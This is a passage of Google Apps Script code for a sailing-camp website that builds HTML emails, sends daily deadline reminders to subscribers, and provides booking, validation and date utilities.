<style>@media (min-width:521px){.h1{font-size:62px!important}}@media (max-width:520px){.pad{padding-left:18px!important;padding-right:18px!important}.stk{display:block!important;width:auto!important}.pic{border-radius:13px 13px 0 0!important}.pin{width:52px!important}.gd{padding:0 0 14px!important}.feat{height:190px!important}.h2{font-size:33px!important}.h1{font-size:50px!important}.hud{padding:12px 10px 13px!important}.hudn{font-size:22px!important}.top{height:110px!important}}</style></head>
<body style="margin:0;padding:0;background:#050e22"><div style="display:none;max-height:0;overflow:hidden">${esc_(o.preview)}</div>
<table ${M_TABLE} width="100%" bgcolor="#050e22"><tr><td align="center">
<table ${M_TABLE} width="100%" bgcolor="#050e22" style="max-width:640px;text-align:left">
<tr><td class="pad" background="${hero}" style="padding:22px 28px 0;background:#050e22 url('${hero}') center top/cover no-repeat">
  <a href="${SITE}/" style="font:800 16px/1 ${M_FONT};letter-spacing:1.6px;color:#ffffff;text-decoration:none">BEYOND THE <span style="font-weight:500;color:#8fb5ff">SHIFT</span></a>
  <div class="top" style="height:130px;line-height:1px;font-size:1px">&nbsp;</div>
  <p style="margin:0 0 12px;${M_CAPS};font-size:12px;color:#ffd27a">${esc_(o.tag)}</p>
  <h1 style="margin:0;${mHead_(32, '#8fb5ff')}">${esc_(o.small)}<br><span class="h1" style="${mHead_(46)};line-height:.95">${esc_(o.big)}</span></h1>
  ${o.intro ? `<p style="margin:16px 0 0;font:500 16px/1.6 ${M_FONT};color:#dbe6f6">${o.intro}</p>` : ''}
  ${o.buttons ? `<div style="padding-top:20px">${o.buttons}</div>` : ''}
  <div style="padding-top:16px">${mHud_(o.hud)}</div>
  <p style="margin:10px 0 0;font:500 10px/1.4 ${M_FONT};color:#8193b2;text-align:right">Photo: James Foster</p></td></tr>
${o.main ? row(o.main).replace('44px', '30px') : ''}
${camps ? row(camps) : ''}
<tr><td style="padding:44px 0 0"><table ${M_TABLE} width="100%"><tr><td class="pad" bgcolor="#082048" background="${grid}" style="padding:40px 28px 34px;background:#082048 url('${grid}')">${mGuides_(o.items)}</td></tr></table></td></tr>
${row(`<h2 class="h2" style="margin:0 0 10px;${mHead_(34)}">Question about a camp?</h2><p style="margin:0 0 18px;font:500 15px/1.6 ${M_FONT};color:#a3b3cb">Send James a message on WhatsApp.</p>${mBtn_('https://wa.me/447503175777?text=' + encodeURIComponent('Hi James, I have a question about the camps: '), 'Message James', 'wa')}`)}
<tr><td class="pad" style="padding:34px 28px 40px"><div style="border-top:1px solid #233a66;padding-top:20px;font:500 12px/1.65 ${M_FONT};color:#a3b3cb">
  <p style="margin:0 0 10px">Dates and deadlines are set by each event's organisers and can move. Always check the official event page before you apply or enter.</p>
  <p style="margin:0 0 10px">You're getting this because this address was put on a deadline list on our <a href="${SITE}/calendar/" style="color:#8fb5ff">season calendar</a>.</p>
  <p style="margin:0"><a href="${manage}" style="color:#8fb5ff;font-weight:700">Change your lists or unsubscribe</a> · <a href="${SITE}/privacy/" style="color:#8fb5ff">Privacy</a></p></div></td></tr>
</table></td></tr></table></body></html>`;
}
/* Same as sendMail_, plus a plain-text version for apps that show no design. */
function mSend_(to, subject, html, text, s) {
  const opts = { to, subject, htmlBody: html, body: text, name: s.sender_name || 'Beyond the Shift' };
  if (s.reply_to) opts.replyTo = s.reply_to;
  MailApp.sendEmail(opts);
}
function mText_(lead, items, token) {
  return `${lead}\n\n${items.map(d => `${remindDay_(d.start)}: ${d.name}${d.url ? '\n' + d.url : ''}`).join('\n\n')}\n\nOur camps: ${SITE}/camps/\nOur guides: ${SITE}/advice/\n\nDates can move: check the official event page.\nChange your lists or unsubscribe: ${SITE}/reminders/?t=${encodeURIComponent(token)}`;
}

function remindWelcome_(email, res, s) {
  const data = remindData_(), today = remindToday_();
  const items = remindItems_(res.lists, data).filter(d => d.start > today), more = items.length - 5, fresh = res.fresh || !res.added.length;
  const names = res.added.map(k => remindLabel_(k, data)), subject = fresh ? 'Deadline reminders: you\'re on the list' : 'Deadline reminders: added ' + names.join(', ');
  const hud = items.length ? [['First one', mDate_(items[0].start, 'd MMM'), mDate_(items[0].start, 'EEEE')], ['Your dates', String(items.length), 'this season'], ['We email', '9am', 'the day before']] : [['We email', '9am', 'the day before']];
  const main = (items.length ? mTitle_('On your list', 'Your dates') + mDates_(items.slice(0, 5), more) : '')
    + (res.news ? `<p style="margin:18px 0 0;font:500 14px/1.6 ${M_FONT};color:#c9d5e6">You also asked for camp news, so we'll email you when there is some. Reply any time to stop that.</p>` : '')
    + `<p style="margin:16px 0 0;font:500 13px/1.6 ${M_FONT};color:#a3b3cb">Not you? Use the unsubscribe link at the bottom and we won't email you again.</p>`;
  const html = mPage_({ tag: 'Deadline reminders', small: fresh ? 'You\'re on' : 'More dates', big: fresh ? 'the list' : 'added',
    intro: 'We\'ll email you at <b style="color:#ffffff">9am the day before</b> each date on your list.', hud, main, items, token: res.token,
    buttons: mBtn_(SITE + '/calendar/', 'Open the calendar') + mBtn_(SITE + '/reminders/?t=' + encodeURIComponent(res.token), 'Change your lists', 'line'),
    preview: items.length ? `Next: ${items[0].name}, ${remindDay_(items[0].start)}.` : 'Your deadline reminders are on.' });
  mSend_(email, subject, html, mText_('You\'re on the list. We\'ll email you at 9am the day before each of these:', items, res.token), s);
}
/* due = this person's deadlines tomorrow; next = what else is coming up on their lists */
function remindEmail_(due, next, data, token) {
  const d = due[0], one = due.length === 1, opens = x => / opens?$/i.test(x.name);
  const parts = x => { const ev = data.events[x.of], rest = ev && x.name.indexOf(ev.name + ' ') === 0 ? x.name.slice(ev.name.length + 1) : ''; return rest ? [ev.name, rest] : ['', x.name]; };
  const links = x => (x.url ? mBtn_(x.url, 'Official event page') : '') + mBtn_(SITE + '/calendar/#event=' + encodeURIComponent(x.id), 'On our calendar', 'line');
  const place = ev => { const v = String(ev.venue || '').split(/,\s*/), last = v.pop(); return [last, v.join(', ')]; };
  const upcoming = next.length ? mTitle_('Coming up', 'Next on your list') + mDates_(next.slice(0, 3)) : '';
  const common = { items: due.concat(next), token, preview: `${remindDay_(d.start)}. Check the official event page for the exact time.` };
  if (one) {
    const ev = data.events[d.of], [small, big] = parts(d), hud = [[opens(d) ? 'Opens' : 'Deadline', mDate_(d.start, 'd MMM'), mDate_(d.start, 'EEEE')]];
    if (ev && ev.start) hud.push(['Event dates', mSpan_(ev.start, ev.end), mDate_(ev.start, 'yyyy')]);
    if (ev && ev.venue) hud.push(['Where'].concat(place(ev)));
    return mPage_(Object.assign(common, { tag: opens(d) ? 'Opens tomorrow' : 'Deadline tomorrow', small: small || 'Tomorrow', big, intro: esc_(d.note || ''), hud, buttons: links(d), main: upcoming }));
  }
  const cards = due.map(x => { const [small, big] = parts(x), ev = data.events[x.of];
    return `<table ${M_TABLE} width="100%" bgcolor="#0c1d3d" style="margin:0 0 16px;border-radius:14px;border:1px solid #233a66;border-collapse:separate"><tr><td class="pad" style="padding:22px 24px 14px">
      <p style="margin:0 0 7px;${M_CAPS};color:#ffd27a">${opens(x) ? 'Opens tomorrow' : 'Deadline tomorrow'}</p><p style="margin:0 0 10px;${mHead_(20, '#8fb5ff')}">${small ? esc_(small) + '<br>' : ''}<span class="h2" style="${mHead_(36)}">${esc_(big)}</span></p>
      ${ev ? `<p style="margin:0 0 10px;font:700 14px/1.5 ${M_FONT};color:#a3b3cb">${esc_(mSpan_(ev.start, ev.end))}${ev.venue ? ' · ' + esc_(ev.venue) : ''}</p>` : ''}
      ${x.note ? `<p style="margin:0 0 14px;font:500 15px/1.6 ${M_FONT};color:#e6edf7">${esc_(x.note)}</p>` : ''}<div style="padding-top:6px">${links(x)}</div></td></tr></table>`; }).join('');
  return mPage_(Object.assign(common, { tag: remindDay_(d.start), small: 'Tomorrow', big: due.length + ' dates', intro: '', buttons: '',
    hud: [['Tomorrow', mDate_(d.start, 'd MMM'), mDate_(d.start, 'EEEE')], ['Opening', String(due.filter(opens).length), 'tomorrow'], ['Deadlines', String(due.filter(x => !opens(x)).length), 'tomorrow']],
    main: cards + (upcoming ? `<div style="padding-top:26px">${upcoming}</div>` : '') }));
}

/* Daily at 9am UK time (setup() adds the trigger): email everyone whose lists include a deadline TOMORROW.
 * One email per person, however many deadlines they have tomorrow. Safe to run twice: it notes the day it sent. */
function sendDeadlineReminders() {
  const props = PropertiesService.getScriptProperties(), today = remindToday_(), tomorrow = remindToday_(1);
  if (props.getProperty('REMIND_SENT') === today) return 'Already sent today';
  const s = settings_();
  let data;
  try { data = remindData_(true); }
  catch (err) { notifyAdmins_(s, 'Deadline reminders: could not read the calendar', `<p>${esc_(String(err))}</p><p>No reminders went out today.</p>`); throw err; }
  const due = data.deadlines.filter(d => d.start === tomorrow);
  props.setProperty('REMIND_SENT', today);
  if (!due.length) return 'Nothing due tomorrow';
  const people = rows_('Reminders').filter(r => r.status === 'Active' && r.email && r.token)
    .map(r => ({ r, items: remindItems_(remindLists_(r.lists), { deadlines: due }) })).filter(x => x.items.length);
  let sent = 0, failed = 0;
  people.forEach(({ r, items }) => {
    if (MailApp.getRemainingDailyQuota() <= MAIL_RESERVE) { failed++; return; }
    const subject = items.length === 1 ? 'Tomorrow: ' + items[0].name : items.length + ' deadlines tomorrow';
    const next = remindItems_(remindLists_(r.lists), data).filter(d => d.start > tomorrow);
    try {
      mSend_(r.email, subject, remindEmail_(items, next, data, r.token), mText_(items.length === 1 ? 'This deadline is tomorrow:' : 'These deadlines are tomorrow:', items, r.token), s);
      update_('Reminders', r._row, { last_sent: new Date(), sent_count: Number(r.sent_count || 0) + 1 });
      sent++;
    } catch (err) { console.error('Reminder to ' + r.email + ' failed: ' + err); failed++; }
  });
  if (failed) notifyAdmins_(s, `Deadline reminders: ${failed} not sent`, `<p>${sent} reminders sent for ${esc_(due.map(d => d.name).join(', '))}; ${failed} could not be sent (daily email limit or an error). Check the Apps Script executions log.</p>`);
  return `Sent ${sent}, failed ${failed}`;
}
/* Run from the editor to see what would go out tomorrow, and what a reminder looks like (sent to you only). */
function testDeadlineReminder() {
  const data = remindData_(true), me = Session.getEffectiveUser().getEmail();
  const next = data.deadlines.filter(d => d.start > remindToday_())[0];
  console.log('Deadlines read from the site: ' + data.deadlines.length + '. Next: ' + (next ? next.start + ' ' + next.name : 'none'));
  console.log('People on lists: ' + (sh_('Reminders') ? rows_('Reminders').filter(r => r.status === 'Active').length : 0));
  if (next) remindWelcome_(me, { token: 'TEST', lists: ['ev:' + next.of], added: ['ev:' + next.of], fresh: true }, settings_());
  if (next) mSend_(me, 'Test: tomorrow: ' + next.name, remindEmail_([next], remindItems_(['ev:' + next.of], data).filter(d => d.start > next.start), data, 'TEST'), mText_('This deadline is tomorrow:', [next], 'TEST'), settings_());
  return 'Two samples sent to ' + me;
}

/* ---------------- Small utilities ---------------- */

function settings_() { const o = {}; rows_('Settings').forEach(r => { if (r.key) o[r.key] = String(r.value); }); return o; }
function bank_(s) { return { account_name: s.bank_account_name || '', sort_code: s.bank_sort_code || '', account_number: s.bank_account_number || '' }; }
function campOut_(c, bookings) {
  const left = placesLeft_(c, bookings);
  const t = terms_(c, new Date());
  return { camp_id: c.camp_id, title: c.title, start: iso_(c.start), end: iso_(c.end), venue: c.venue, price: Number(c.price || 0),
    late_fee: Number(c.late_fee || 0), late_now: t.late, price_now: Number(c.price || 0) + t.fee, payment_due_now: iso_(t.due),
    places_left: left, places_label: placesLabel_(c, left), full: left === 0, capped: capacity_(c) > 0 };
}
/* What a booking made on `now` costs and when it must be paid (see PAY_DAYS). */
function terms_(camp, now) {
  const today = startOfDay_(now);
  const start = startOfDay_(new Date(camp.start));
  const weekBefore = addDays_(start, -PAY_DAYS);
  const late = today > weekBefore;
  const inAWeek = addDays_(today, PAY_DAYS);
  const due = late ? today : (inAWeek < weekBefore ? inAWeek : weekBefore);
  return { late, fee: late ? Number(camp.late_fee || 0) : 0, due };
}
function sailorOut_(x, s) {
  return { sailor_id: x.sailor_id, first_name: x.first_name, surname: x.surname, dob: String(x.dob), rig: String(x.rig), sail_number: String(x.sail_number),
    club: x.club, image_consent: yes_(x.image_consent), show_on_list: yes_(x.show_on_list), medical_done: medicalDone_(x, s) };
}
function fail_(msg, code) { const e = new Error(msg); e.user = true; e.code = code; throw e; }
function json_(o) { return ContentService.createTextOutput(JSON.stringify(o)).setMimeType(ContentService.MimeType.JSON); }
function hash_(s) { return Utilities.computeDigest(Utilities.DigestAlgorithm.SHA_256, s, Utilities.Charset.UTF_8).map(b => ((b + 256) % 256).toString(16).padStart(2, '0')).join(''); }
function shortId_() { return Utilities.getUuid().replace(/-/g, '').slice(0, 8).toUpperCase(); }
function cleanEmail_(e) {
  e = String(e || '').trim().toLowerCase();
  /* Ordinary address characters only: no quotes, brackets or "=" a formula or an email header could use. */
  if (!/^[a-z0-9_][a-z0-9._%+'-]*@[a-z0-9-]+(\.[a-z0-9-]+)*\.[a-z]{2,}$/.test(e) || e.length > 120) fail_('Please enter a valid email address.');
  return e;
}
/* Cloudflare Turnstile check (see TURNSTILE_VERIFY). Does nothing until TURNSTILE_SECRET is set. Fails closed:
 * if Cloudflare can't be reached, no code is sent, and the error offers the booking form. */
function checkHuman_(token) {
  const secret = PropertiesService.getScriptProperties().getProperty('TURNSTILE_SECRET');
  if (!secret) return;
  const msg = "We couldn't check you're not a robot. Please refresh the page and try again.";
  if (!token) fail_(msg, 'BUSY');
  let ok = false;
  try {
    const r = UrlFetchApp.fetch(TURNSTILE_VERIFY, { method: 'post', payload: { secret, response: String(token).slice(0, 2048) }, muteHttpExceptions: true });
    ok = JSON.parse(r.getContentText()).success === true;
  } catch (err) { console.error('Turnstile check failed', err); }
  if (!ok) fail_(msg, 'BUSY');
}
function text_(v, max, required) {
  const t = String(v === undefined || v === null ? '' : v).trim().slice(0, max);
  if (required && !t) fail_(`Please fill in: ${required}.`);
  return t.replace(/^=+/, ''); // stop formulas being injected into the sheet
}
function esc_(s) { return String(s === undefined || s === null ? '' : s).replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c])); }
function norm_(s) { return String(s || '').toLowerCase().replace(/[^a-z]/g, ''); }
function yes_(v) { return v === true || String(v).toUpperCase() === 'Y'; }
function pick_(o, keys) { const r = {}; keys.forEach(k => { r[k] = o[k] === undefined ? '' : String(o[k]); }); return r; }
function byId_(list, key) { const m = {}; list.forEach(x => { m[x[key]] = x; }); return m; }
function iso_(d) { if (!d) return ''; const x = d instanceof Date ? d : new Date(d); return isNaN(x) ? String(d) : Utilities.formatDate(x, TZ, 'yyyy-MM-dd'); }
function niceDate_(d) { const x = d instanceof Date ? d : new Date(d); return isNaN(x) ? String(d) : Utilities.formatDate(x, TZ, 'EEE d MMM yyyy'); }
function addMinutes_(d, m) { return new Date(d.getTime() + m * 60000); }
function addDays_(d, n) { const x = new Date(d); x.setDate(x.getDate() + n); return x; }
function startOfDay_(d) { const x = new Date(d); x.setHours(0, 0, 0, 0); return x; }
function endOfDay_(d) { const x = new Date(d); x.setHours(23, 59, 59, 999); return x; }
